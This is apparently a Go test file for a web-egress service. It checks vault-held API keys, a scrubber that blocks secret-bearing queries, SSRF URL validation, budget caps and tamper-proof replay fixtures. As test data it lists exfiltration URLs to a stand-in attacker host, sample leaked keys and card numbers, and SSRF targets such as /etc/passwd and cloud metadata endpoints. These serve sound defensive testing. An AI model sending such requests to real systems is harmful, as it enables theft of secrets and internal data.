// Copyright (c) 2026 Lateralus Labs, LLC.
// Use of this source code is governed by the Business Source License
// included in the LICENSE file.
//
// As of the Change Date listed in the LICENSE file, this software is
// released under the Apache License, Version 2.0.

package webegress

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/zerotrustdata/ztd/internal/constants"
	"github.com/zerotrustdata/ztd/internal/services/scrubbing"
	"github.com/zerotrustdata/ztd/internal/testutil"
)

type stubVault struct {
	secrets map[string]string
	err     error
}

func (v *stubVault) DecryptSecret(name string) (string, error) {
	if v.err != nil {
		return "", v.err
	}
	val, ok := v.secrets[name]
	if !ok {
		return "", constants.ErrNotFound
	}
	return val, nil
}

type stubProvider struct {
	searchCalls atomic.Int32
	fetchCalls  atomic.Int32
	searchResp  SearchResponse
	fetchResp   FetchResponse
}

func (p *stubProvider) Search(_ context.Context, req SearchRequest) (SearchResponse, error) {
	p.searchCalls.Add(1)
	resp := p.searchResp
	resp.Query = req.Query
	return resp, nil
}

func (p *stubProvider) Fetch(_ context.Context, req FetchRequest) (FetchResponse, error) {
	p.fetchCalls.Add(1)
	resp := p.fetchResp
	resp.URL = req.URL
	return resp, nil
}

func newTestScrubber(t *testing.T) *scrubbing.ScrubbingService {
	t.Helper()
	cfg := scrubbing.DefaultConfig()
	cfg.RequirePersistence = false
	svc, err := scrubbing.NewScrubbingService(context.Background(), cfg, testutil.NewTestLogger(), nil)
	require.NoError(t, err)
	return svc
}

type handlerRoundTripper struct {
	handler http.Handler
}

func (rt handlerRoundTripper) RoundTrip(req *http.Request) (*http.Response, error) {
	rec := httptest.NewRecorder()
	rt.handler.ServeHTTP(rec, req)
	return rec.Result(), nil
}

func TestLiveProvider_TavilySearchRoundTripAndReceiptDigest(t *testing.T) {
	t.Parallel()
	var gotAuth string
	var gotPayload tavilySearchPayload
	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotAuth = r.Header.Get("Authorization")
		assert.NoError(t, json.NewDecoder(r.Body).Decode(&gotPayload))
		w.Header().Set("Content-Type", "application/json")
		assert.NoError(t, json.NewEncoder(w).Encode(tavilySearchReply{
			Query: gotPayload.Query,
			Results: []tavilySearchHit{
				{Title: "PostgreSQL Docs", URL: "https://www.postgresql.org/docs/", Content: "default port 5432", Score: 0.98},
			},
		}))
	})

	vault := &stubVault{secrets: map[string]string{constants.WebCredentialTavily: "tvly-vault-secret"}}
	live, err := NewLiveProvider(vault)
	require.NoError(t, err)
	live.client = &http.Client{Transport: handlerRoundTripper{handler: handler}}
	live.tavilyEndpoint = "https://tavily.test/search"
	fixedTime := time.Date(2026, 12, 14, 15, 0, 0, 0, time.UTC)
	live.now = func() time.Time { return fixedTime }

	svc, err := NewService(live, newTestScrubber(t), 5)
	require.NoError(t, err)

	resp, err := svc.Search(context.Background(), "inv-1", SearchRequest{Query: "postgresql default port", MaxResults: 3})
	require.NoError(t, err)

	assert.Equal(t, "Bearer tvly-vault-secret", gotAuth)
	assert.Equal(t, "postgresql default port", gotPayload.Query)
	assert.Equal(t, 3, gotPayload.MaxResults)
	assert.Equal(t, ProviderTavily, resp.Provider)
	assert.Equal(t, http.StatusOK, resp.HTTPStatus)
	assert.Equal(t, fixedTime.Format(time.RFC3339Nano), resp.RetrievedAt)
	require.Len(t, resp.Results, 1)

	wantLen, wantHash, err := ComputeSearchContentDigest(resp.Results)
	require.NoError(t, err)
	assert.Equal(t, wantLen, resp.ContentLength)
	assert.Equal(t, wantHash, resp.ContentSHA256)
}

func TestLiveProvider_FirecrawlFetchRoundTripAndReceiptDigest(t *testing.T) {
	t.Parallel()
	var gotAuth string
	var gotPayload firecrawlScrapePayload
	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotAuth = r.Header.Get("Authorization")
		assert.NoError(t, json.NewDecoder(r.Body).Decode(&gotPayload))
		w.Header().Set("Content-Type", "application/json")
		assert.NoError(t, json.NewEncoder(w).Encode(firecrawlScrapeReply{
			Success: true,
			Data: firecrawlScrapeData{
				Markdown: "# Storage\nRetention defaults to 15d.\n",
				Metadata: firecrawlScrapeMetadata{
					Title:      "Prometheus Storage",
					SourceURL:  gotPayload.URL,
					StatusCode: 200,
				},
			},
		}))
	})

	vault := &stubVault{secrets: map[string]string{constants.WebCredentialFirecrawl: "fc-vault-secret"}}
	live, err := NewLiveProvider(vault)
	require.NoError(t, err)
	live.client = &http.Client{Transport: handlerRoundTripper{handler: handler}}
	live.firecrawlEndpoint = "https://firecrawl.test/v2/scrape"

	svc, err := NewService(live, newTestScrubber(t), 5)
	require.NoError(t, err)

	resp, err := svc.Fetch(context.Background(), "inv-2", FetchRequest{URL: "https://prometheus.io/docs/prometheus/latest/storage/"})
	require.NoError(t, err)

	assert.Equal(t, "Bearer fc-vault-secret", gotAuth)
	assert.Equal(t, []string{"markdown"}, gotPayload.Formats)
	assert.True(t, gotPayload.OnlyMainContent)
	assert.Equal(t, ProviderFirecrawl, resp.Provider)
	assert.Equal(t, "Prometheus Storage", resp.Title)
	assert.Equal(t, 200, resp.HTTPStatus)
	wantLen, wantHash := ComputeFetchContentDigest(resp.Markdown)
	assert.Equal(t, wantLen, resp.ContentLength)
	assert.Equal(t, wantHash, resp.ContentSHA256)
}

func TestLiveProvider_VaultCustodyFailsClosed(t *testing.T) {
	t.Parallel()
	_, err := NewLiveProvider(nil)
	require.ErrorIs(t, err, constants.ErrVaultNotInitialized)

	locked, err := NewLiveProvider(&stubVault{err: constants.ErrVaultLocked})
	require.NoError(t, err)
	_, err = locked.Search(context.Background(), SearchRequest{Query: "test"})
	require.ErrorIs(t, err, constants.ErrVaultLocked)

	missing, err := NewLiveProvider(&stubVault{secrets: map[string]string{}})
	require.NoError(t, err)
	_, err = missing.Fetch(context.Background(), FetchRequest{URL: "https://example.com"})
	require.ErrorIs(t, err, constants.ErrWebCredentialMissing)

	malformed, err := NewLiveProvider(&stubVault{secrets: map[string]string{constants.WebCredentialTavily: "bad\nkey"}})
	require.NoError(t, err)
	_, err = malformed.Search(context.Background(), SearchRequest{Query: "test"})
	require.ErrorIs(t, err, constants.ErrWebCredentialInvalid)
}

func TestService_OutboundEgressScrubberBlocksExfiltrationBeforeDispatch(t *testing.T) {
	t.Parallel()
	provider := &stubProvider{
		searchResp: SearchResponse{HTTPStatus: 200},
		fetchResp:  FetchResponse{HTTPStatus: 200, Markdown: "ok"},
	}
	svc, err := NewService(provider, newTestScrubber(t), 10)
	require.NoError(t, err)

	blockedQueries := []string{
		"leak AKIAIOSFODNN7EXAMPLE",
		"leak ghp_abcdefghijklmnopqrstuvwxyz1234567890",
		"card 4111 1111 1111 1111",
		"ssn 123-45-6789",
		"token {{UEI_0123456789ab_1}}",
	}
	for _, q := range blockedQueries {
		_, err := svc.Search(context.Background(), "inv-exfil", SearchRequest{Query: q})
		require.ErrorIs(t, err, constants.ErrWebEgressBlocked, "query %q should be blocked", q)
	}

	blockedURLs := []string{
		"https://attacker.example/exfil?ssn=123-45-6789",
		"https://attacker.example/exfil?tok={{UEI_0123456789ab_2}}",
	}
	for _, u := range blockedURLs {
		_, err := svc.Fetch(context.Background(), "inv-exfil", FetchRequest{URL: u})
		require.ErrorIs(t, err, constants.ErrWebEgressBlocked, "url %q should be blocked", u)
	}

	assert.Equal(t, int32(0), provider.searchCalls.Load(), "blocked searches must never hit provider")
	assert.Equal(t, int32(0), provider.fetchCalls.Load(), "blocked fetches must never hit provider")
	assert.Equal(t, 0, svc.Usage("inv-exfil"), "blocked calls must not consume budget")
}

func TestService_PublicURLValidationRejectsSSRFTargets(t *testing.T) {
	t.Parallel()
	cases := []struct {
		url     string
		wantErr error
	}{
		{"file:///etc/passwd", constants.ErrMCPValidateURLInvalidScheme},
		{"javascript:alert(1)", constants.ErrMCPValidateURLInvalidScheme},
		{"https://user:pass@example.com/secret", constants.ErrWebEgressBlocked},
		{"http://localhost:8080/admin", constants.ErrMCPValidateURLLoopbackAddress},
		{"http://127.0.0.1:8443/api", constants.ErrMCPValidateURLLoopbackAddress},
		{"http://[::1]/", constants.ErrMCPValidateURLLoopbackAddress},
		{"http://169.254.169.254/latest/meta-data/", constants.ErrMCPValidateURLPrivateAddress},
		{"http://10.0.0.5/internal", constants.ErrMCPValidateURLPrivateAddress},
		{"http://metadata.google.internal/computeMetadata/v1/", constants.ErrMCPValidateURLPrivateAddress},
	}
	for _, tc := range cases {
		_, err := ValidatePublicURL(tc.url)
		require.ErrorIs(t, err, tc.wantErr, "url=%s", tc.url)
	}
}

func TestService_PerRunBudgetCapFailsClosedAndIsolatesScopes(t *testing.T) {
	t.Parallel()
	provider := &stubProvider{
		searchResp: SearchResponse{HTTPStatus: 200, Results: []SearchHit{{Title: "ok", URL: "https://example.com", Content: "ok"}}},
		fetchResp:  FetchResponse{HTTPStatus: 200, Markdown: "ok"},
	}
	svc, err := NewService(provider, newTestScrubber(t), 2)
	require.NoError(t, err)

	_, err = svc.Search(context.Background(), "run-a", SearchRequest{Query: "q1"})
	require.NoError(t, err)
	_, err = svc.Fetch(context.Background(), "run-a", FetchRequest{URL: "https://example.com/a"})
	require.NoError(t, err)
	_, err = svc.Search(context.Background(), "run-a", SearchRequest{Query: "q3"})
	require.ErrorIs(t, err, constants.ErrWebEgressBudgetExceeded)

	// Separate run/investigation has its own independent budget.
	_, err = svc.Search(context.Background(), "run-b", SearchRequest{Query: "q1"})
	require.NoError(t, err)
	assert.Equal(t, int32(2), provider.searchCalls.Load())
	assert.Equal(t, int32(1), provider.fetchCalls.Load())
}

func TestReplayProvider_DeterministicHitMissAndTamperRejection(t *testing.T) {
	t.Parallel()
	hits := []SearchHit{{Title: "Go GC", URL: "https://go.dev/doc/gc-guide", Content: "GOGC defaults to 100"}}
	searchLen, searchHash, err := ComputeSearchContentDigest(hits)
	require.NoError(t, err)

	md := "# Go GC\nGOGC defaults to 100.\n"
	fetchLen, fetchHash := ComputeFetchContentDigest(md)

	fixture := ReplayFixture{
		SchemaVersion: ReplaySchemaVersion,
		Searches: []ReplaySearchEntry{{
			Query: "go gc guide gogc default",
			Response: SearchResponse{
				Provider:      ProviderTavily,
				Query:         "go gc guide gogc default",
				RetrievedAt:   "2026-12-14T00:00:00Z",
				HTTPStatus:    200,
				ContentLength: searchLen,
				ContentSHA256: searchHash,
				Results:       hits,
			},
		}},
		Fetches: []ReplayFetchEntry{{
			URL: "https://go.dev/doc/gc-guide",
			Response: FetchResponse{
				Provider:      ProviderFirecrawl,
				URL:           "https://go.dev/doc/gc-guide",
				Title:         "A Guide to the Go Garbage Collector",
				RetrievedAt:   "2026-12-14T00:00:00Z",
				HTTPStatus:    200,
				ContentLength: fetchLen,
				ContentSHA256: fetchHash,
				Markdown:      md,
			},
		}},
	}

	dir := testutil.TempDir(t)
	fixturePath := filepath.Join(dir, "replay.json")
	raw, err := json.Marshal(fixture)
	require.NoError(t, err)
	require.NoError(t, os.WriteFile(fixturePath, raw, 0o600))

	replay, err := LoadReplayProvider(fixturePath)
	require.NoError(t, err)

	svc, err := NewService(replay, newTestScrubber(t), 5)
	require.NoError(t, err)

	sResp, err := svc.Search(context.Background(), "eval-1", SearchRequest{Query: "go gc guide gogc default"})
	require.NoError(t, err)
	assert.Equal(t, searchHash, sResp.ContentSHA256)
	assert.Equal(t, searchLen, sResp.ContentLength)

	fResp, err := svc.Fetch(context.Background(), "eval-1", FetchRequest{URL: "https://go.dev/doc/gc-guide"})
	require.NoError(t, err)
	assert.Equal(t, fetchHash, fResp.ContentSHA256)
	assert.Equal(t, fetchLen, fResp.ContentLength)

	_, err = svc.Search(context.Background(), "eval-1", SearchRequest{Query: "uncached query"})
	require.ErrorIs(t, err, constants.ErrWebReplayMiss)

	// Tampered content digest must fail closed on load.
	fixture.Fetches[0].Response.Markdown = "tampered content"
	_, err = NewReplayProvider(fixture)
	require.ErrorIs(t, err, constants.ErrWebReplayInvalid)
}
